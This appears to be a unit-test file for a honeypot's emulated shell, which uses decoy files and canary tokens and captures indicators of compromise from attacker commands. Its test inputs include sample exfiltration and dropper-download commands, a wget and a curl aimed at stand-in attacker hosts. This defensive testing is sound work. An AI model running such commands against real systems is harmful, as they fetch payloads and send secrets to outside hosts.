"""Unit tests for the Northstar FakeVFS and dictionary command dispatcher."""

from __future__ import annotations

from honeypot.config import CanaryConfig, PersonaConfig
from honeypot.emulation.virtual_fs import FakeVFS


def test_vfs_initial_state_and_navigation() -> None:
    vfs = FakeVFS(PersonaConfig(), CanaryConfig())
    assert vfs.cwd == "/home/deploy"
    assert vfs.execute("pwd").output.strip() == "/home/deploy"

    ls_out = vfs.execute("ls -la").output
    for expected in ("NOTES.txt", ".env", ".bash_history", "deploy-status.sh", "ssh_config"):
        assert expected in ls_out

    # Path traversal cannot escape VFS root
    vfs.execute("cd ../../../../..")
    assert vfs.execute("pwd").output.strip() == "/"

    # Missing or non-directory targets fail cleanly
    err = vfs.execute("cd /home/deploy/NOTES.txt").output
    assert "Not a directory" in err
    err2 = vfs.execute("cd /nonexistent").output
    assert "No such file or directory" in err2


def test_vfs_decoy_files_and_persona_commands() -> None:
    vfs = FakeVFS(PersonaConfig(), CanaryConfig())

    env_file = vfs.execute("cat .env").output
    assert "ATHENA_CANARY_TOKEN_" in env_file
    assert "northstar_prod" in env_file

    notes = vfs.execute("cat ~/NOTES.txt").output
    assert "Northstar Analytics" in notes

    nginx_log = vfs.execute("cat /var/log/nginx/access.log").output
    assert "/v1/internal/summarize" in nginx_log

    assert vfs.execute("whoami").output.strip() == "deploy"
    assert "uid=1000(deploy)" in vfs.execute("id").output
    assert "northstar-prod-01" in vfs.execute("uname -a").output
    assert "gunicorn" in vfs.execute("ps aux").output
    assert "NORTHSTAR_API_KEY=" in vfs.execute("env").output
    assert "cat .env" in vfs.execute("history").output


def test_vfs_wget_curl_are_inert_and_record_iocs() -> None:
    vfs = FakeVFS(PersonaConfig(), CanaryConfig())

    res_wget = vfs.execute(
        "wget --post-data='secret=1' http://198.51.100.99/dropper.sh"
    )
    assert "Temporary failure in name resolution" in res_wget.output
    assert len(res_wget.network_captures) == 1
    cap = res_wget.network_captures[0]
    assert cap.tool == "wget"
    assert "http://198.51.100.99/dropper.sh" in cap.urls
    assert cap.body == "secret=1"
    assert "198.51.100.99" in cap.iocs.ipv4s

    res_curl = vfs.execute(
        "curl -H 'X-Exfil: token123' -d 'payload=abc' https://c2.invalid/beacon"
    )
    assert "Could not resolve host" in res_curl.output
    assert len(res_curl.network_captures) == 1
    ccap = res_curl.network_captures[0]
    assert ccap.tool == "curl"
    assert ccap.headers.get("X-Exfil") == "token123"
    assert ccap.body == "payload=abc"
    assert "c2.invalid" in ccap.iocs.domains


def test_vfs_unknown_command_and_exit() -> None:
    vfs = FakeVFS()
    unknown = vfs.execute("python3 -c 'print(1)'")
    assert "command not found" in unknown.output
    assert unknown.should_exit is False

    bye = vfs.execute("exit")
    assert bye.should_exit is True
    assert "logout" in bye.output
